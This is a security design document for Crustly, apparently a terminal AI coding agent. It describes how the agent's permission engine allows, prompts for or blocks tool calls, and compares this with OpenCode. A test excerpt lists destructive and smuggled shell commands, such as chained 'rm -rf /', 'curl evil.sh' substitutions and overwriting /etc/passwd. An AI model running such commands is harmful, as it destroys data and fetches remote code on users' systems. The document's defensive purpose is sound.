# 🔒 Crustly's Security & Permission Model

This document explains how Crustly decides whether a tool call (file write,
shell command, etc.) runs automatically, prompts for approval, or is
blocked outright — and how that compares to other terminal AI coding
agents. See `differentiation-strategy-vs-opencode.md` (repo root) for the
competitive context this document supports.

Every claim below is backed by code in this repository, referenced by file
and line so you can verify it yourself rather than take the doc's word for
it.

---

## The core idea: a composable policy engine, not a single on/off switch

Every tool call goes through a `PermissionPolicy` before it executes:

```rust
// src/llm/tools/sandbox.rs
pub trait PermissionPolicy: Send + Sync {
    fn evaluate(&self, tool_name: &str, inputs: &Value) -> PolicyDecision;
}
```

`ToolRegistry::execute` evaluates this policy tree **before every tool
call** — there's no code path that skips it. A policy returns one of three
outcomes, and the distinction between the first two is deliberate, not
incidental (`sandbox.rs` lines 12-19):

| `PolicyDecision` | Meaning |
|---|---|
| `Trusted` | Explicitly vouched for — runs **without** an approval prompt. |
| `Allow` | Permitted, but still **prompts** the user for approval. |
| `Deny(reason)` | Blocked outright, with a reason shown to the user. |

> A rule that merely has *no objection* returns `Allow` — it still prompts.
> Only a rule that **affirmatively vouches** for these specific inputs may
> return `Trusted`. This is why the default policy (`AllowAll`, when
> nothing is configured) can't silently bypass approval: "no opinion" and
> "trusted" are different types, not different values of the same flag.

Individual rules compose via `AndPolicy` (every rule must permit) and
`OrPolicy` (first rule to make a call wins) — `SecurityConfig::to_policy()`
(`src/config/mod.rs` lines 65-85) builds exactly this kind of chain from
your `config.toml`, rather than hard-coding a single security check.

---

## The built-in rules

### Path boundary enforcement

`PathBoundaryRule` / `check_path` (`sandbox.rs`, `fn check_path` line 406)
denies any file operation whose resolved path escapes the project root —
including via symlinks and `../../` traversal. Both the candidate path and
the root are canonicalized before comparison, and the code separately
handles the case of a path that **doesn't exist yet** (e.g. a file about
to be created) by resolving the nearest existing ancestor instead of
failing outright. It's tested against symlinked roots, Windows'
`\\?\`-prefixed verbatim paths, and paths that don't exist yet in a
subdirectory — edge cases that a naive string-prefix check would miss.

### Bash command allowlisting — resistant to operator smuggling

On Windows the shell is PowerShell, and `allow_bash` applies to the
`powershell` tool, more strictly: PowerShell runs code inside arguments
(`echo (Remove-Item a)`), so only a command made of plain characters is
trusted (`is_plain_powershell`). `deny_tools = ["bash"]` denies PowerShell too
where it takes the place of `bash` (`[tools] shell`).

`BashCommandAllowlist` (`sandbox.rs`) checks only the first token of a
shell command against `security.allow_bash`. That's deliberately narrow:
an allowlisted, **operator-free** command (`cargo test`) is `Trusted` (no
prompt); anything else — including a listed program combined with a shell
operator — falls back to `Allow` (still prompts, never silently
bypassed). Verified directly by
`bash_allowlist_never_trusts_shell_operator_chaining` (`sandbox.rs` line
705), which asserts that all of the following stay at `Allow` (prompt),
never `Trusted`:

```
git status && rm -rf /
git status & rm -rf /
git status; rm -rf /
cargo run || rm -rf /
git log | sh
cargo run `curl evil.sh`
git status $(rm -rf /)
git log > /etc/passwd
git diff < <(curl evil.sh)
git commit -m "x $(rm -rf /)"
```

A companion test (`bash_allowlist_permits_quoted_operator_characters`,
line 735) confirms the inverse doesn't over-trigger either: operator
characters **inside quotes** (`git commit -m "fix; bug"`) are correctly
recognized as literal text, not live shell operators, and stay `Trusted`
when the base command is allowlisted — so the allowlist isn't so
paranoid it blocks ordinary commit messages.

Note the asymmetry: none of the chaining examples above are hard-`Deny`ed
either. They reach the normal approval prompt, which shows the full
command verbatim — an explicit human approval of `git status && rm -rf /`
is informed consent, not a bypass. A regression test
(`bash_allowlist_allows_unlisted_operator_free_command_to_reach_approval`,
line 687) exists specifically because an earlier version wrongly
hard-denied unlisted-but-safe commands (`mkdir exercice1`), so that even an
explicit user approval could never make them run.

### Git commands that can lose work

`allow_bash = ["git"]` trusts git, but not with your uncommitted work. Each git
command is classed: reading runs, writing follows the usual rules, and one that
can destroy something always asks, whatever the mode, the allowlist or an
approved plan say. The prompt states what would be lost, and your answer covers
that one command. What Crustly does not recognise counts as destructive. With
nobody to answer, it is refused. Forced pushes are refused outright by default.

Commands the agent starts find Crustly first under the name `git`, so
`sh release.sh` cannot hide a `git reset --hard` either. This is a guard
against accidents, not a sandbox: a program that calls git by its full path or
deletes files itself is not stopped. MCP servers run without it; their git
tools ask by name. Moved branches are reported afterwards, and the checkpoint
holds the files. See the [git guide](GIT_GUIDE.md).

### Tool and path denylists

`DenyToolRule` (glob-matched against tool names) and `DenyPathPrefixRule`
(prefix-matched against `path`/`file_path`/`directory`/`dir`/`pattern`
input fields) implement `security.deny_tools` and `security.deny_paths` —
hard blocks that no approval prompt can override.

---

## Configuration

```toml
[security]
# Programs that may run without a prompt (first token match only — see
# above for why operators always still prompt).
allow_bash = ["cargo", "git", "ls", "cat", "grep"]

# Absolute path prefixes that are always denied, no matter what.
deny_paths = ["/etc", "/root/.ssh"]

# Tool names that are always denied (glob patterns supported).
deny_tools = ["web_fetch"]
```

With no `[security]` section at all, the default is `AllowAll` — every
tool call reaches the approval prompt (never silently trusted, never
silently blocked). Note: at the time of writing, `config.toml.example`
does not yet include a `[security]` example block — this document reflects
the actual `SecurityConfig` struct (`src/config/mod.rs`) rather than the
example file, which is worth updating to match.

### Plan Mode approval gating

Separately, `[plan_mode] mode` (`PlanExecMode`) sets how much runs without
asking:

| Mode | Behaviour |
|---|---|
| `interactive` (default) | You approve the plan, then each file change and command as it comes. Commands in `allow_bash` do not ask. |
| `auto_plan` | You approve the plan, then changes to the files it lists run without asking. Changes to other files, MCP tools, HTTP requests and commands not in `allow_bash` still ask. |
| `full_auto` | No approval prompts, except in Architect / Editor, which still asks for changes outside the approved proposal and for destructive operations. |

Architect / Editor has its own approval: approving a proposal authorizes
changes to the files it names. This does not change how Plan Mode asks. See the
[guide](ARCHITECT_GUIDE.md).

With no approved plan running, `auto_plan` behaves like `interactive`. In every
mode, `security.deny_tools` and `security.deny_paths` are checked first, and no
approval overrides them.

A repository's own configuration cannot set `auto_plan` or `full_auto`: they
are ignored there with a warning. `interactive` is accepted. Nor can it trust
commands: its `security.allow_bash` is ignored unless it only narrows yours,
and its `deny_paths` and `deny_tools` are added to yours. Nor can it name
programs that Crustly starts by itself: its `[[mcp.servers]]` and
`[memory.code_knowledge] command` are ignored. Nor can it send your API keys
and code to another machine: the addresses it sets for model servers
(`base_url`, `endpoint`, Ollama's `host`, `[memory.embeddings] base_url`) are
ignored unless they are on this machine (`localhost`, `127.0.0.1`, `::1`) or
already in your configuration.

### Images

Images go to a remote provider only with `[privacy] allow_images = true` in
your own configuration; a repository's can only refuse, and its `local = true`
on an endpoint does not count. In doubt, a destination is remote. A message
with an image is not passed to the `[fallback]` provider without that key.
Whether a model reads images never changes this.

What an image says changes no permission: each tool call passes the same gate.
`/visual-debug analyze`, `diagnose` and `compare` also offer the model no tool
that writes, runs commands or reaches the network, and refuse any it calls.
Images are stored under names made of identifiers, and only regular files under
that directory are read or deleted. The secret scan does not read images. See
the [guide](IMAGES_GUIDE.md).

---

### Checks of a project

Crustly runs a project's checks after a change (see the
[Verification Guide](VERIFICATION_GUIDE.md)). A check starts only if `[security]`
does not deny it as a `bash` call, and you trusted it: for this project, for this run
(`--trust-verification`), or by its program in your own `allow_bash`. Trust is
kept in Crustly's database by a hash of the command and the scripts it points
to; a repository, a model, an approved plan, `FullAuto` and `--auto-approve`
cannot give it. Checks do not get the variables that hold provider keys.

**It is not a sandbox.** A trusted `cargo test` runs whatever the project's
tests and build scripts say, also what the model just wrote, with your rights
and network access.

---

## Read-only requests

[Ask mode](ASK_CODE_GUIDE.md), Plan view, the architect and read-only sub-agents
run read-only requests. There, a rule comes before everything else on this page:

> A call runs only if its tool declares it read-only (`Tool::is_read_only`).
> The default is no.

- It is checked before the policy, the Auto Mode, `allow_bash`, `--auto-approve`
  and any prompt, and again when the tool runs (`ToolRegistry::execute`). None of
  them can loosen it.
- **There is no shell**, and no list of safe commands. `git status` can start a
  program named in the repository's Git configuration, and `cargo check` runs the
  project's build scripts. `git_inspect` reads Git without starting a process.
- `web_fetch`, `web_search` and `http_request` are refused, so that instructions
  hidden in a file cannot have your code sent out. No setting changes this.
- An MCP tool is refused unless you list it in `read_only_tools`, in your own
  configuration. Crustly cannot verify such a tool: the list rests on your word.
  A listed tool asks before each call, `full_auto` included, shows all its
  arguments, and is refused when nobody can answer.

What it does not cover: the conversation, with what was read, goes to your
model's provider; Crustly writes its own files under `.crustly/` and in its
database; and Code requests are unchanged, so `web_fetch` and `web_search` still
run there without asking.

A repository's own configuration can set `[agent] default_mode = "ask"` and a
lower `[agent.ask] max_tool_rounds`, nothing looser.

---

## How this compares to other terminal AI agents

An independent architecture comparison of Claude Code, Codex, Cline, and
OpenCode describes OpenCode's permission model as:

> *"OpenCode uses Go channels to create a clean blocking-approval
> pattern... OpenCode has no sandbox, no rule engine, no hooks — just a
> channel and a human."*

OpenCode's model asks once per session and remembers the approval — simple
and fast, but with no composable rule engine, no distinction between
"permitted" and "explicitly trusted," and no dedicated protection against
operator-chaining tricks (it does parse commands with `tree-sitter` to
flag risky patterns, which is real but architecturally different from a
rule engine with denylists and allowlists). Crustly's model is more
deliberately layered: a typed three-way decision, composable rules, hard
denylists that survive even `full_auto` plan mode, and test coverage for a
specific, named bypass class (shell operator chaining past an allowlist).

This is not a claim that Crustly is "unhackable" — see the limits below —
only that its permission engine is structurally deeper than OpenCode's by
design, not by accident.

---

## What this model does *not* do (honest limits)

- **No OS-level sandboxing.** There's no seccomp/container/VM isolation
  around an approved bash command — once a command is approved (by the
  allowlist as `Trusted`, or by the user at the prompt), it runs with the
  full privileges of the Crustly process. The policy engine controls
  *whether and when to ask*, not *what an approved command can do once
  running*.
- **`full_auto` plan mode removes the human from task-level decisions.**
  The `[security]` denylists still apply, but there's no approval prompt
  to catch something the denylist didn't anticipate. Treat `full_auto` as
  an explicit trust decision, not a safety net.
- **The allowlist matches the first token only.** It's a convenience for
  reducing prompt fatigue on genuinely safe, argument-free-of-danger
  commands (`git status`, `cargo test`) — not a substitute for reading
  what you approve at the prompt for anything else.

---

## Verifying this yourself

```bash
cargo test --lib llm::tools::sandbox
```

Read `src/llm/tools/sandbox.rs` directly — the test module at the bottom
of the file is the actual specification of this behavior, not this
document. If this guide and the code ever disagree, the code is correct
and this file needs updating.
